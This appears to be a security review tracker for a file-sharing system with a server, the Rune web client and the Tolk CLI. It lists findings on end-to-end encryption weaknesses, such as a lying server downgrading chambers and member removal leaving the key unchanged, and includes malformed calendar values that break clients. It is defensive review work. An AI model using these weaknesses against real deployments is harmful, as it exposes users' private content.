#### R10-CODE-1: Every response-converting write path must keep two rules (mark the transaction rollback-only, and register the callbacks by completion status): a shared transaction outcome handler is proposed; AbstractManager and SocketHub are large

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Owner decision (maintainability; not a security finding)
- Where: core/Transactions.java; ShareBean :185, :207, :229; ManagementBean :206, :337; FeatureBean :216; peers/SettingsSharing :74-116; AbstractManager.java (2,139 lines: session :398, locking :556, recovery :1035, Circle keys :1210, authorization :1549, roles :1825, persistence :2109); SocketHub.java (2,001 lines)
- What: REVIEW_CODEX.md (2026-12-13, a release and security review at c6266d99; its recommendation is "hold security sign-off"; its priorities are its own release judgment, not the rating of this file): the explicit rollback handling is right and to be kept; the risk is that each new write path has to preserve both rules. It proposes a shared outcome handler, tests for every write family of a failure after the first mutation and during the commit (database state, cached settings, outbound notifications, release of capacity; `SettingsSharingJtaTest` and `WriteLimitJtaTest` are the patterns), then the extraction of one responsibility per change: first the role and credential decision away from the lock and reload code (kept by `AbstractAuthorizationRaceTest`), then the accounting of socket resources behind one release (kept by `SocketHubUnsentTest`), and no simultaneous rewrite of the cryptography and the transactions in a release candidate.
- Reproduction: Not applicable.
- Status (2026-12-13): raised by REVIEW_CODEX.md ("Architecture and controls": transaction boundaries and change isolation), a recommendation, not verified by us beyond the claim in the title: it states the sizes itself (AbstractManager 2,139 lines, SocketHub 2,001 lines) and says size alone is no finding.
- To close it: The owner decides if and when; it is a refactoring, not a fix, and the model freeze is not touched.

#### R10-CRYPTO-3: The clearing of the temporary key arrays in `HybridKem` and `DataFormat` is not exception-safe: a provider exception before the fills leaves them

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: core/jce/HybridKem.java :87-141, :157-183; core/jce/DataFormat.java :294-300
- What: REVIEW_CODEX.md (2026-12-13, a release and security review at c6266d99; its recommendation is "hold security sign-off"; its priorities are its own release judgment, not the rating of this file): use `finally` at the owner of each allocation, document which methods consume their input arrays, and test the successful and the exceptional cleanup with synthetic buffers and a test double which throws; make only a best-effort claim for managed memory (provider copies exist). The review also asks, for the format properties to preserve, for independently generated compatibility vectors (HybridKem), cross-checks of full, streamed and ranged reads at the chunk boundaries (DataFormat), golden encodings of null, empty, time and binary values on each database (RowSeal), versioned fixtures from a previous release on every supported JDK and database, and a cryptographer's review of the hybrid composition before any formal protocol claim; those are release evidence (see PQC-1) and not rows.
- Reproduction: Read.
- Status (2026-12-13): reported by REVIEW_CODEX.md (low priority hardening), confirmed by us by reading that the clearing is not in a `finally`: `HybridKem.java` :176-182 fills `ikm`, `ssKem`, `ssEcdh` and `kek` after the derivation (no `finally` in the file), and `DataFormat.java` :296-297 fills the encoded secret after `Crypto.deriveKey`, so a provider exception before that skips the fills. The review itself found no evidence that these bytes crossed a trust boundary. Related note of the Mistral review: CRYPTO3 (R-DEVKEY-2: the vault key `k` is a bearer secret extractable on card-receiving devices; a design note inside the owner's decision D2/D8/D9, revisit with device revocation).
- To close it: `finally` blocks and the two tests.

#### R10-TEST-3: Quarkus warns of a split package `net.haugr.eds.core.socket`: the test helper `UnsentProbe` in eds-quarkus is in the package of the module eds-core

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: eds-quarkus/src/test/java/net/haugr/eds/core/socket/UnsentProbe.java
- What: REVIEW_CODEX.md (2026-12-13, a release and security review at c6266d99; its recommendation is "hold security sign-off"; its priorities are its own release judgment, not the rating of this file): a test packaging concern; the helper must stay out of shipped artifacts and no production visibility is to be widened to remove a test warning.
- Reproduction: Read.
- Status (2026-12-13): reported by REVIEW_CODEX.md ("Runtime observations"), confirmed by us that the helper exists in that package of the test tree (`eds-quarkus/src/test/java/net/haugr/eds/core/socket/UnsentProbe.java` is the only file in it); the warning itself was not run by us.
- To close it: Move the helper to a package of its own in the test tree of eds-quarkus, or keep it and say why.

#### R9-E2E-1: Tolk does not encrypt the names of files and folders in a chamber, and neither client sends a Name Key

- Severity: High; read in the code again by the coordinator
- Scope: Chambers; relevance: Tolk improvements (T9) and Rune
- Where: eds-cli/internal/commands/transfer.go :120 (`AddData{DataName: dest.name}`), files.go :142, :199, :387-402; service/files.go :19-44, :139; tui/io.go, filespane.go :164; eds-cli/internal/e2e (no function for a name); eds-quarkus/src/main/webui/src/e2e/names.ts (`protectName`, `revealName`); no `nameKey` in webui/src or eds-cli
- What: E2E.md ("Names"), SECURITY.md :58 and TOLK.md :342 say a client encrypts the name in a chamber and sends a Name Key, so the stone sees ciphertext. Rune encrypts; Tolk has no code for it: `tolk send "tax return 2026.pdf" work:Vault` stores the name readable by the stone and in a dump of the database. The other way round, a file Rune wrote shows in `tolk ls` under its Base64url ciphertext and can not be addressed by its name. No client sends a Name Key, so the stone's check of a name which exists already does nothing in a chamber (two files of one name in one folder). Found by four reviewers; the Tolk reviewer showed it on the fake stone (the entry is found under the plain name, the content starts with `EDSE`). NAMES-CHAMBER-1 knew only that Tolk checks fewer name rules.
- Reproduction: `tolk room new --chamber`, `tolk send <file>`, read `eds_metadata.name`.
- Owner (2026-12-10): Tolk works with neither rooms nor chambers nor features, only with the regular files which are saved, and how it is to support end-to-end encryption has no design yet (R9-TOLK-9). So the fix on Tolk's side is not to port the name encryption but to keep Tolk out: it shows a chamber as one and refuses to read or write in it. The Name Key is then Rune's alone to build, or to take out of E2E.md. Owner (2026-12-11): this row belongs to the Tolk improvements (T9); the state of end-to-end support in Tolk is that there is none, Tolk refuses a chamber.
- Step done (tickets T1 and T2, 2026-12-11): Tolk refuses the files of a chamber with exit 7 (fail closed, a fresh read of the room's row at each destination), refuses chat, entries, calendar, plan, location and member changes in a chamber, and its chamber code (`internal/e2e`, device memory, `tolk key`, `room new --chamber`) is deleted; what is left is the part in Rune and the stone, and Tolk's end-to-end design (T9).
- To close it: Tolk: refuse every file act in a chamber (send, get, ls of names, mkdir, rename, mv, cp, the TUI too) with a line which says to use Rune, and take the chamber code out of Tolk or park it, until end-to-end encryption in Tolk has a design. Rune: send the Name Key with a vector in `vectors.json`, or take the Name Key out of E2E.md and SECURITY.md. The documents: E2E.md, SECURITY.md :58 and TOLK.md :342 no longer say that Tolk encrypts names.

#### R9-E2E-2: The removal of a member often leaves the key of a chamber unchanged, without a word: always in Tolk's TUI, in several cases in Tolk's CLI and in Rune

- Severity: High; read in the code again by the coordinator
- Scope: Chambers; relevance: Fix first (Rune)
- Where: eds-cli/internal/tui/rooms.go :395-404 (`removeMember` calls `RemoveTrustee` only); commands/rooms.go :663-673 (the one caller of `ChangeKey`, only for `KindReady`); eds-quarkus/src/main/webui/src/account.ts :288-299 (`removeMember`), e2e/rooms.ts :358-378 (`changeKey`)
- What: TOLK.md and E2E.md say a removal changes the key. It does not when: the removal is done in `tolk chat` (never); the device which removes is locked, waiting or behind, or is the Stone Administrator who is not a member (both clients: no key change and no note); the member leaves by themselves, or the account is deleted (Rune); the key change fails after the removal went through (both: the member is gone from the list and no command or button does the change later). The one who left keeps the key in force and, with the stone or a copy of its database, reads what is written afterwards, which is the adversary a chamber is for. Nothing records that a change is owed, and no other administrator's client takes it up.
- Reproduction: Remove a member of a chamber in `tolk chat`; the version of `circleKey` is as before.
- Owner (2026-12-10): Tolk works with neither rooms nor chambers nor features, only with the regular files which are saved, and how it is to support end-to-end encryption has no design yet (R9-TOLK-9). Tolk's part of this row closes when Tolk no longer removes members of a chamber (or no longer administers rooms at all). Rune's part stays as written.
- Step done (tickets T1 and T2, 2026-12-11): Tolk refuses the files of a chamber with exit 7 (fail closed, a fresh read of the room's row at each destination), refuses chat, entries, calendar, plan, location and member changes in a chamber, and its chamber code (`internal/e2e`, device memory, `tolk key`, `room new --chamber`) is deleted; Tolk can no longer change a chamber's members; what is left is Rune. Ticket T3, 2026-12-11: the words "always in Tolk's TUI" are closed with the TUI.
- To close it: One function "remove and change the key" in each client, used by every front end, which changes the key first (the remaining members, an empty secret for the one removed) and then removes; refuse or warn when this device can not change the key; an explicit "change the key" (`tolk key rotate --room`, a button for administrators); a client of an administrator which is ready changes the key when it sees that the set of Trustees shrank.

#### R9-E2E-3: A stone which lies turns a chamber into a plain room on a device which has not seen it yet, and the member writes in clear

- Severity: High; read in the code again by the coordinator
- Scope: Chambers; relevance: Decided (owner, 2026-12-13)
- Where: eds-quarkus/src/main/webui/src/e2e/rooms.ts :86-92 (`open`: no `circleKey` -> `stripped` only if `knownChambers` has it, else PLAIN), :175-178 (`protect` returns the plain bytes for a room); eds-cli/internal/service/chamber.go :309-334 (the same; a 403 or 404 for the Circle is taken as "it is a room"); service/device.go :78-108
- What: Both clients learn that a room is a chamber from the `circleKey` the stone answers. The guard ("stripped") works only where the device remembers the chamber: not in a new browser profile, a private window, after the site data was cleared, with a new Tolk configuration, or in Tolk as long as the device has no account key (nothing is kept then, where Rune keeps the list in any case). A stone which leaves the mark out gets the content in clear. Tolk's device memory is also lost in silence (a file which is missing, cut or fails its check "starts anew") and is written whole through one fixed temporary name without a lock, so a long-running TUI overwrites what `tolk key accept` stored. Neither SECURITY.md ("What a chamber protects against", :67-84, which ends "The claims stop at what the table says") nor E2E.md names this.
- Reproduction: Not run. A stone answering `getCircleById` without `circleKey` to a browser profile which never opened the chamber.
- Owner (2026-12-10): Tolk works with neither rooms nor chambers nor features, only with the regular files which are saved, and how it is to support end-to-end encryption has no design yet (R9-TOLK-9). Tolk's part closes with R9-E2E-1; but a Tolk which treats what the stone calls a plain room as one still uploads in clear into a chamber the stone hides, so "Tolk refuses chambers" needs the same answer to "how does a device know".  Rune's part stays. Owner (2026-12-11): this is becoming critical: there must be a clear distinction whether end-to-end encryption applies from the creation of a Circle, and it can not change once set. That is the flag of R9-E2E-6, now raised to High; the flag is the stone's own answer, so against a stone which lies it still needs something the client holds from elsewhere (the invitation, the creator, a second device). **Decided (owner, 2026-12-13, after discussion):** Rune and Tolk handle chambers autonomously; a passphrase prompt is an opt-in for security-minded people, never the default. For Rune the row is closed for 2.0 as a documented limit: Rune is served by the stone, so a client served by the stone is as honest as the stone (SECURITY.md already says so), and Rune restarts often and loses its browser memory, which is why nothing may depend on it beyond what the stone answers. What is built covers an honest stone: the chamber flag from the stone with the cross-check against the shared value (R9-E2E-6, built and merged). No vault list (it would need the passphrase at every chamber, against the principle), no value the Session may write, no stone change, and the administrator signature stays rejected for 2.0. The Tolk part moves into T9: Tolk keeps its own list of chambers in its own encrypted container and needs no prompt; a client which does not take its code from the stone (Tolk, or a future phone app) is where the defence matters. SECURITY.md and E2E.md say exactly this.
- Step done (tickets T1 and T2, 2026-12-11): Tolk refuses the files of a chamber with exit 7 (fail closed, a fresh read of the room's row at each destination), refuses chat, entries, calendar, plan, location and member changes in a chamber, and its chamber code (`internal/e2e`, device memory, `tolk key`, `room new --chamber`) is deleted; the one partial defence in Tolk (the device memory) is gone: the row stays, an accepted limit and input to T9 (how does a device know what a stone ought to hold). Step done (R9-E2E-6, 2026-12-11): the flag is the stone's answer from the creation on and a client treats a disagreement of the flag and the shared value as a chamber it can not write to; a device which never saw a chamber against a stone which leaves out both signals still takes it for a room (the flow tests pin it). The closing piece is R9-E2E-3b.
- To close it: Closed for Rune as a documented limit (2026-12-13): the sentence is in SECURITY.md ("What a chamber protects against") and E2E.md ("What the stone still sees", "Open decisions"), which say what is protected, what is a limit, and for whom. Nothing left to build in Rune or the stone. Tolk: T9 (its own list of chambers in its own encrypted container, no prompt, a lock and a temporary file of its own, a warning when the device file fails to open).

#### R9-E2E-4: The content of a file in a chamber is sealed with an empty context, so a stone can serve file A of a chamber as file B of the same chamber (what is left of the lying-stone list)

- Severity: Medium; traced by the reviewer
- Scope: Chambers; relevance: Partly fixed: (d) merged (a355258a, 2026-12-13); what is left is the pairing of a name with its content, a limit of the stone
- Where: eds-cli/internal/service/chamber.go :342-357, e2e/e2e.go :396-431, :516-529; eds-quarkus/src/main/webui/src/e2e/device.ts :83-92, e2e/rooms.ts :320-351, components/room-members.ts :65; eds-cli/internal/commands/chamber.go :254-300 (`key accept`); service/chamber.go :680 (`NewEncrypter(..., circleID, "", nil)`); e2e/convention.ts :2, e2e/e2e.go :2 ("suite 1: P-384")
- What: (a) A room key of the stone's own making: a Trustee secret is an anonymous wrap to the member's public key, and everything in its label is known to the stone; with a `circleKey` whose `earlier` is empty the stone gives a member a key it made, the client is "ready", and what that member writes from then on the stone reads (old content looks like an ordinary key change). No colluding member is needed; both clients. (b) The memory of member keys is per browser profile (and per Tolk device file): on a fresh one every key is "new", is remembered and gets the room key at sight; the repair runs before the fingerprints are drawn and nothing says that a key was just trusted. (c) `tolk key accept <user>` takes whatever key the stone serves at that moment, wraps the room key to it and prints the fingerprint afterwards. (d) The content of a file is sealed with an empty context, so a stone can serve file A of a chamber as file B of the same chamber. (e) The keys of a chamber are wrapped with P-384 alone, while a room's keys in the stone use ML-KEM-1024 with P-384: the stricter mode has the weaker protection against a future quantum computer, and SECURITY.md (:38, :44, :73) and the README do not say that chambers differ.
- Reproduction: Not run.
- Owner (2026-12-10): Tolk works with neither rooms nor chambers nor features, only with the regular files which are saved, and how it is to support end-to-end encryption has no design yet (R9-TOLK-9). Owner, 2026-12-11: Tolk is to work with chambers (T9), not stay out of them, so SECURITY.md :74 ("read by a client which does not take its code from it (Tolk)") remains the intended protection. Until T9 is built Tolk refuses chambers (T1), so for now no client gives it and the cell reads "not protected". **Decided (owner, 2026-12-13, after discussion):** (a) a room key of the stone's own making and (b) a fresh profile which trusts keys at sight are documented limits for Rune on the same reasoning as R9-E2E-3 (a client served by the stone is as honest as the stone; Rune loses its browser memory often; a passphrase prompt is an opt-in, never the default); the remembering of the first key seen, which exists today (`e2e/device.ts` `checkKey`), is kept and SECURITY.md says it. (c) `tolk key accept` falls away with Tolk's deleted chamber commands and returns with T9. (e) The keys of a chamber are wrapped with P-384 alone, while a room's keys use ML-KEM-1024 with P-384: said in SECURITY.md and E2E.md (the README does not claim otherwise: it shows ML-KEM-1024 and P-384 only for the Member's private keys in a room, so it is left); the hybrid suite stays with PQC-1. **(d) was open and is built and merged since 2026-12-13 (see the step above); the text which follows is what the owner decided on.** **Recommendation (designer, for the owner): do (d) before the freeze.** After go-live the context of a content is part of every stored file, and a change would need a migration of every chamber (a read fallback for the old empty context, or re-encryption by each client); before it there is no data to carry. **Cost (derived from the code, not measured): about 8 hours, in Rune and the vectors only; no stone change (the stone never reads the context), no load test, and nothing in Tolk now: `eds-cli/internal/e2e` is deleted in Tolk (T1/T2), T9 builds on the convention as it then stands.** The convention is in E2E.md ("Content") and `eds-quarkus/src/main/webui/src/e2e/convention.ts` (`contentWriter`, `contentReader`: `aad = header | "|" circleId "|" context`, context empty for a file). The id is known when a file is written: `media.ts` `store()` registers the object with `postData` first and seals after (:228-231), so the context can be `file|<dataId>`. Work: `store` (media.ts:231), the reads in `viewOf` (media.ts:118, from preview.ts:60), `moveToRoom` (media.ts:162: the new object gets a new id and the content is sealed again for it, as today), `downloads.ts:262` (the transfer needs the id), the document read and write through `documentPorts` (media.ts:402-415, to be traced), E2E.md "Content" and its list of contexts, the vectors (`vectors/e2e-v1.py`, `e2e/vectors.json`, the tests of the convention) and a flow test which serves file A as file B and expects a refusal. The thumbnail is written with the file's id known but read by the stone's own thumbnail id, so it needs the file's id passed to `thumbnailView` (media.ts:131-139; in the estimate). The name of a file is sealed before the object has an id (`postData`), so a name stays swappable between files of one chamber: a limit, to be said. Rune never copies within a chamber (R-COPY-1, Q7) and the stone will refuse copy and move across chambers (R9-E2E-7), so no operation of the stone leaves content under another id. Sequence it with R9-E2E-7: both touch the write path of a chamber.
- Step done (2026-12-13, a355258a): (d) is merged: Rune seals and opens the content of a file with the context `file|<id of the Data Object>` and of a thumbnail with `thumbnail|<id of the file>` (3f25313a, bee709e7), FEATURES.md reserves `file`, `thumbnail` and `name` as feature names (4919eeaf), E2E.md and SECURITY.md say what is bound and what is not (33117023); R4 reviewed, correction round applied. A stone can no longer serve file A of a chamber as file B. What stays the stone's: the pairing of a name with its content (the name is sealed before the object has an id), and entries have the same weakness; E2E.md lists both with a rollback within one object and a writer with the key. Not checked by a run of ours on a real stone. Step done (tickets T1 and T2, 2026-12-11): Tolk refuses the files of a chamber with exit 7 (fail closed, a fresh read of the room's row at each destination), refuses chat, entries, calendar, plan, location and member changes in a chamber, and its chamber code (`internal/e2e`, device memory, `tolk key`, `room new --chamber`) is deleted; what is left is the part in Rune and the stone.
- To close it: (d) Done (merged a355258a): the id of the object in the context of its content. What is left: the pairing of a name with its content and the entries, which only the stone can bind (a change of the stone, not planned); R10-FEAT-1 closes the reserved first words for every client. Done as documents (2026-12-13): (a) and (b) as limits for Rune, (c) with T9, (e) as a sentence in SECURITY.md and E2E.md; the hybrid suite is PQC-1.

#### R9-E2E-5: States of a chamber from which neither client finds its way back

- Severity: Medium; traced by the reviewer
- Scope: Chambers; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/e2e/rooms.ts :103-109, :342-348, :368-374, :381-383; e2e/convention.ts :156-166, :373-377; account.ts :132-147; invitation.ts :42-68; e2e/identity.ts :101-128; components/keys-dialog.ts :99-121; eds-cli/internal/service/chamber.go :573; commands/account.go :292-314, commands/chamber.go :80-85, :153-160
- What: (a) A member whose public key is not a point of the curve (set through the API by any member, READ too; the stone stores what it is given) makes Rune's `repair()` and `changeKey()` throw for the whole chamber, every 5 to 30 s for as long as it is open, and `addMember` for that account; Tolk checks the point and treats it as no key. (b) An invitation which was accepted but whose secret was lost before it was adopted (a reload or a closed tab while the recovery key is copied; the secret is in the memory of the page only) leaves the member without the key for good: `repair()` leaves a secret of the kind "invite" alone and the administrator sees "invited, not joined yet". (c) A secret wrapped to a key the member has replaced is "current" to the administrator and unreadable to the member; the "The key changed, Check, accept" flow repairs nothing (both clients; plausible, a path of Tolk which clears it was not ruled out). (d) One entry of `earlier` in `circleKey` which can not be read makes every `protect` and `reveal` of the chamber fail on the device (both clients). (e) The recovery key of new chamber keys is shown once, after the stone has stored the vault: if the tab dies (Rune), or a later step of `tolk accept`, `key create` or `room new --chamber` fails in JSON mode (Tolk: the note is silent there and the text "Tolk keeps it in the container" is untrue), it was never seen, and no flow of Rune or Tolk makes new keys for an account which has a vault ("the person sets up new keys" of E2E.md can not be reached; `forgetAccountKey` is never called). (f) `createRoom` in Rune and `room new --chamber` in Tolk leave a plain room of the wanted name when the second step fails.
- Reproduction: Not run (read in the code by the reviewers of Rune and of Tolk).
- Owner (2026-12-10): Tolk works with neither rooms nor chambers nor features, only with the regular files which are saved, and how it is to support end-to-end encryption has no design yet (R9-TOLK-9). The Tolk halves of (c), (d), (e) and (f) fall away with its chamber commands; Rune's stay.
- Step done (tickets T1 and T2, 2026-12-11): Tolk refuses the files of a chamber with exit 7 (fail closed, a fresh read of the room's row at each destination), refuses chat, entries, calendar, plan, location and member changes in a chamber, and its chamber code (`internal/e2e`, device memory, `tolk key`, `room new --chamber`) is deleted; what is left is the part in Rune and the stone.
- To close it: (a) check the point in `parsePublicKey` and skip that member; (b) adopt before the dialog which blocks, adopt when the link is opened for an account already logged in, let an administrator repair after a fingerprint check; (c) a client which can not open its own secret empties it; (d) skip the bad version and tell; (e) a "new keys" flow with the passphrase in both clients, the recovery key shown before the commit or always on stderr; (f) delete the room or say so.

#### R9-E2E-7: The stone does not refuse clear content in a chamber, nor a copy or move of content between a chamber and a room, also the same chamber

- Severity: Medium; read in the code again by the coordinator
- Scope: Chambers; relevance: Own ticket (follow-up of R9-E2E-6; touches the upload path: a 15 minute load test)
- Where: eds-core upload path (ProcessDataManager, ProcessDataRequest circle fields), thumbnails, features and chat in a chamber; E2E.md, "Clients that do not know chambers" and "The outer form"
- What: With the flag the stone knows a chamber, but it still accepts content without the convention header (`EDSE`), entries of features in clear, and a copy or move which carries content from a chamber into a room (or the other way). A client which does not know chambers can therefore write clear content into a chamber, and a copy takes chamber content into a room. The owner decided 2026-12-11 that the stone refuses copy and move between Circles when either is a chamber. Since R9-E2E-4 (d) the content is bound to its Data Object (`file|<id>`), so a copy or move between a chamber and a room, and also one within the same chamber, gives content which does not open under its new id: the refusal covers the same chamber too (ticket text of R9-E2E-6, 33117023). Rune's own Copy (R-COPY-1, merged 23dc9b6e; a confirm for every chamber source into a plain room, enforced in copyToRoom) is a rule of the client only: the stone does not yet refuse. A change of the stone with its own ticket and a 15 minute load test.
- Reproduction: Not run. Write a file without the convention header into a chamber through the API.
- Owner (2026-12-13): the row stays as it is. It is independent of R9-E2E-3: it protects against clients which do not know chambers, not against a lying stone. It should be sequenced with R9-E2E-4 (d), because both touch the chamber write path.
- To close it: The stone refuses content and entries without the convention header in a chamber, and refuses copy and move between a chamber and any other Circle; tests, a 15 minute load test (the upload path), E2E.md and SECURITY.md say it. About 6 hours (R9-E2E-6.md, step 8).

#### R9-E2E-3b: A device which has never seen a chamber still takes it for a room when a lying stone leaves out both the flag and the shared value

- Severity: Medium; read in the code again by the coordinator
- Scope: Chambers; relevance: Decided (owner, 2026-12-13)
- Where: eds-quarkus/src/main/webui/src/e2e/rooms.ts (open, the remembered chambers); Tolk (T9)
- What: The flag is the stone's own answer, so a stone which lies from the first contact leaves it out as it leaves out the shared value. A device which has not seen the chamber (a new browser profile, cleared site data, a second device) then writes in clear. What helps is something the client holds from elsewhere: a list of the account's chambers kept in the vault (sealed under the account key), so a second device learns it from the vault, not from the stone; the creator and the invitation link already know. An administrator signature over the Circle and its kind was rejected for 2.0 (about 30 hours).
- Reproduction: The flow test "flag false, no value, on a device which never saw it" pins the residual.
- Owner (2026-12-13, after discussion): closed for Rune the same way as R9-E2E-3: a client served by the stone is as honest as the stone, Rune loses its browser memory often, and a passphrase prompt is an opt-in, never the default. The vault list is dropped (a replace of the vault needs the passphrase, so every chamber made or joined would ask for it, against that principle; the alternative, a value the Session may write, is a stone change), and the proposed administrator signature stays rejected for 2.0. The Tolk part is part of T9: Tolk keeps its own list of chambers in its own encrypted container and needs no prompt. E2E.md ("Open decisions") lists the vault list and the signature as considered and not done.
- To close it: Closed for Rune as a documented limit (SECURITY.md, E2E.md). Tolk: T9, its own list in its own container. Nothing else to build.

#### R9-RUNE-1: An open Rune keeps the key of a chamber it has read once: after a key change by another device it goes on writing under the old key

- Severity: Medium; read in the code again by the coordinator
- Scope: Rune; relevance: Fix first (proposal)
- Where: eds-quarkus/src/main/webui/src/e2e/rooms.ts :61-79 (`roomState` kept for the life of the page), :45, :141, :377 (`ROOM_CHANGED` is sent, nothing in `src` listens)
- What: `forgetRooms` runs at logout, on a change of the own keys and on a 412 only. After an administrator removed X and changed the key, every other member with Rune open stays "ready" on the old version: new chat entries, files and names are written under the key X still holds until the tab is loaded anew, and every entry under the new key shows "written under key 2 of the room, which this device does not have". One who is no administrator never heals (`tendChamber` answers `again: false` for ready). No attacker is needed.
- Reproduction: Two browsers in one chamber, change the key in one, write in the other.
- To close it: Forget the room and open it again when a content names a version above the highest held, on the `joined` of the socket and on a reconnect; listen to `ROOM_CHANGED`; refuse to write when the version of the stone's `circleKey` is not the one held.

#### R9-RUNE-2: The chat: a pane which is hidden counts as read to its end, and what is typed while a file uploads is sent as that file's caption

- Severity: Medium; read in the code again by the coordinator
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/components/chat-pane.ts :811-814 (`isAtEnd`), :621-634, :498-516 (`share` reads `this.text.value` after the upload), :232-250 (`show` clears neither the text nor the reply), :256-264, :55, :58, :719-733; notifications.ts :123
- What: (a) A pane with `display: none` has heights of 0, so `isAtEnd()` is true: on a phone (every pane but the one in view is hidden) and for a hidden pane on a desktop each new message of the open room is "seen": no unread mark, no notification, and a second later a read receipt for a message nobody saw. (b) `share()` sends the content of the one text box, which all rooms share, when the upload has ended: text typed meanwhile, also in another room or chamber, is posted as the caption in the room of the upload; a reply chosen in room A stays armed in room B. (c) The answer of `listMembers` is applied without a check of the room shown: names, the delete buttons of an administrator and the "read by everyone" ticks of the room before. (d) The maps of messages and files are never emptied between rooms: a message of a plain room whose `reply` is the id of a chamber message seen before shows that message's author and 80 characters of it as the quote.
- Reproduction: (a) and (b) read in the code by the coordinator; not clicked.
- To close it: (a) `isAtEnd()` is false when the scroller has no layout; (b) take the caption before the upload starts, a draft and a reply per room; (c) `if (this.shown !== shown) return`; (d) empty both maps in `show()`.

#### R9-RUNE-3: The calendar: one entry written by hand takes the calendar of the room from everybody, and a call planned for the room is announced to nobody

- Severity: Medium; read in the code again by the coordinator
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/features/calendar.ts :231-237, :385 (DURATION), :94-100, :553-574, :601-623 (repeat), :116-122; components/calendar-pane.ts :211-214, :527, :1155, :1307, :1323; reminders.ts :48, :52-60 (`allEntries(circleId, 'calendar', 'event', ...)`)
- What: (a) `parseEvent` and `occurrences` throw on values a member can write (`DURATION:PT999999999999H`, `RRULE:FREQ=YEARLY;INTERVAL=8000`) and no caller keeps one bad entry apart: with one `event` entry named `repeat/x` the pane shows an error line to everybody, export and import fail, the reminders of the room stop, and no administrator can remove the entry in Rune, as nothing is drawn. FEATURES.md says "a damaged entry shows as damaged, it does not break the others". (b) The reminders read entries of the kind `event` only; an entry for nobody or for others is stored as `activity`, which is the usual case of a room call: the form promises "Everyone in the room whose Rune is open is told ten minutes before and when it starts" and nobody is told; the reminders also read this month and the next only, so a call which began last month is missed, and a notice for a call longer than about 24.8 days passes a delay above 2^31 ms to `setTimeout` and closes at once. (c) A repeat rule which burns all 6000 tries builds about 12,000 `Intl.DateTimeFormat` on every draw; a few dozen such entries of one writer freeze the calendar (the fault of RUNE4-1, found again).
- Reproduction: (b) read in the code by the coordinator; (a) and (c) by the reviewer.
- To close it: (a) a try around `parseEvent` and `occurrences` per entry, counted as damaged; bounds for DURATION, INTERVAL and COUNT; (b) read both kinds, as the pane does; (c) one formatter per zone and a jump ahead for monthly and yearly rules.

#### R9-RUNE-4: Writes of several steps take the room from what the pane shows now, not from where the act began; panes show the data of the room before

- Severity: Medium; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/components/calendar-pane.ts :1275-1290, :1313-1315; components/plans-pane.ts :57-62, :102-106, :222, :238-243, :288-290, :333-335, :367; components/chat-pane.ts :493-499; media.ts :105-110, :128-136
- What: (a) The import of an `.ics` with 100 events into chamber A (a round trip each) goes on in room B when the person changes the room meanwhile; with a form or "Share in the chat" open, a click on a notification changes the room under it and the entry or the files go to the other room. (b) The plans pane assigns its list before it checks the room, and puts the body of a plan in place after an awaited join without a second check: titles, expenses and balances of room A under room B, with buttons which write to A. (c) The cache of thumbnails is keyed by the thumbnail id alone: a hit goes round the check of the room and of the chamber, so a stone which showed a thumbnail in a plain room shows its own picture as the thumbnail of a chamber file; and a plain room's URL with its token is kept "until logout" and fails when the token has ended.
- Reproduction: Not run.
- To close it: Take `circleId` once at the start of an act and carry it through; assign after the check and check again after each await; key the cache by room and thumbnail id.

#### R9-RUNE-5: Location: the choice to report survives leaving the room, and nothing outside the pane shows that this device reports

- Severity: Medium; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/features/reporter.ts :160-181; components/app.ts :195
- What: `stopReporting` empties the memory only; `localStorage['rune.location.<member>']` keeps the mode of the room and `startReporting` restores it at every login, and a removal by an administrator (the socket's `left`) does not call it at all. A member who chose "track", left or was removed, and is added again (or the feature is switched on again) reports position and track again without being asked; while the access is gone every fix of the position tries a `join`. The one sign of reporting is the select inside the Location pane of that room.
- Reproduction: Not run.
- To close it: Delete the stored choice on `room-left`, on `left` and when the feature is gone; a lasting mark "reports the location to N rooms".

#### R9-RUNE-6: Calls: two entries at once leave a microphone or camera running, "Join" switches the camera on by the caller's choice, and signals are taken from members who are not in the call

- Severity: Medium; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/calls.ts :291-302, :368-402, :486-496, :532-537; features/calls.ts :187-199; components/call-panel.ts :39-43, :120-124; components/chat-pane.ts :313-318; reminders.ts :45
- What: (a) `enter()` checks `this.current` after `getUserMedia` but not after the awaited read of the relay entries: a double click on "Voice call", or Accept during a join, makes two sessions, the stream of the first is never stopped (the capture light stays on until a reload) and its `join` is out. `accept()` does not look whether the call still rings after the permission prompt: an "active" call with nobody, microphone on. (b) The "Join" of the notice "X started a call" and of a due call passes the media of the one who started it: with `video` the camera is asked for (without a prompt if it was allowed before) and the notice does not say it is a video call. (c) `full` is taken from any member of the room while there is no link, so a member who is not in the call keeps everybody from starting or entering one; `RoomCalls.note` removes a peer on `leave` without checking who sent it; each new call id makes a ringing card, a tone and a missed-call notice which never ends, without a cap; in a chamber the sealed signal does not bind its sender, as the location signal does.
- Reproduction: Not run (no browser with a microphone and a camera has seen calls at all: RUNE.md).
- To close it: (a) an "entering" flag set before the first await; in `accept`, look at `ringing` again after `enter`; (b) join with voice, or offer both; (c) `full` only from a peer announced by `here` or `ongoing`, the owner checked in `note`, a cap of ringing per member, the sender in the context.

#### R10-RUNE-3: The top header of Rune is 865 px wide in a room with every feature, so it overflows below 865 px (by 104 px at 761 px, by 65 px at 800 px) and the page with it

- Severity: Medium; read briefly by the coordinator, not reviewed
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/styles.css (`.top`, :197, and the wrap rule at :679); the click step "On a desktop, resized" (eds-quarkus/src/main/webui/scripts/click/click.ts :1895), which now measures with all feature tabs and prints it
- What: Measured by the rails implementer (R-PANES-3): with every feature tab in the room (the room "Vault" of the click test) the header is 865 px wide, so at 761 px it overflows by 104 px and at 800 px by 65 px, and the page overflows too; at 900 and 1000 px it fits. It existed before the rails: measured on 05d700e0 and after. Not reproduced by the reviewer; the figures are the implementer's.
